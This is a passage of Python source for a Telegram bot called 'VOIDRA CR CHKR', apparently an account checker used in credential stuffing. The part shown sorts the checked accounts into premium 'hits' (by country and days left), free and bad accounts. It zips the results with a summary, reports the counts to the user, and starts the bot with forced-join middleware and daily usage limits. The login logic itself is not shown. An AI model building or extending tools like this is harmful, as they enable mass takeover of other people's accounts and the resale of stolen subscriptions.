                zf.writestr(f"hits/by_country/{c}.txt", "\n".join(lines))
            def days(l):
                for p in l.split("|"):
                    if "Days:" in p:
                        v = p.replace("Days:", "").strip()
                        return int(v) if v.isdigit() else 0
                return 0
            zf.writestr("hits/sorted_by_days_left.txt",
                        "\n".join(sorted(premium, key=days, reverse=True)))
        if free:
            zf.writestr("free/free_accounts.txt", "\n".join(free))
        if bad:
            zf.writestr("bad/bad_accounts.txt", "\n".join(bad))
        summary = (
            f"═══ VOIDRA CR CHKR — SUMMARY ═══\n"
            f"Total Checked : {len(accounts)}\n"
            f"Premium Hits  : {len(premium)}\n"
            f"Free Accounts : {len(free)}\n"
            f"Bad/Invalid   : {len(bad)}\n"
            f"─────────────────\n"
            f"Source File   : {msg.document.file_name}\n"
            f"Checked By    : {uid} (@{msg.from_user.username})\n"
            f"Timestamp     : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        )
        zf.writestr("summary.txt", summary)
    buf.seek(0)
    zdata = buf.read()

    await status_msg.edit_text(
        f"✅ <b>VOIDRA CR CHKR Complete</b>\n\n"
        f"👑 Premium: <b>{len(premium)}</b>\n"
        f"🆓 Free:    <b>{len(free)}</b>\n"
        f"❌ Bad:     <b>{len(bad)}</b>\n"
        f"📊 Total:   <b>{len(accounts)}</b>\n\n"
        f"📦 Sending ZIP...")

    await msg.answer_document(
        BufferedInputFile(zdata, filename=f"voidra_cr_{uid}_{int(datetime.now().timestamp())}.zip"),
        caption=(f"📦 <b>VOIDRA CR CHKR Results</b>\n"
                 f"👑 {len(premium)} | 🆓 {len(free)} | ❌ {len(bad)}\n"
                 f"📁 hits/ · free/ · bad/ · summary.txt"))

# ============ MAIN ============
async def main():
    await init_db()
    dp.message.middleware(ForceJoinMiddleware())
    dp.include_router(router)
    asyncio.create_task(reset_daily_limits())
    log.info("VOIDRA CR CHKR starting...")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
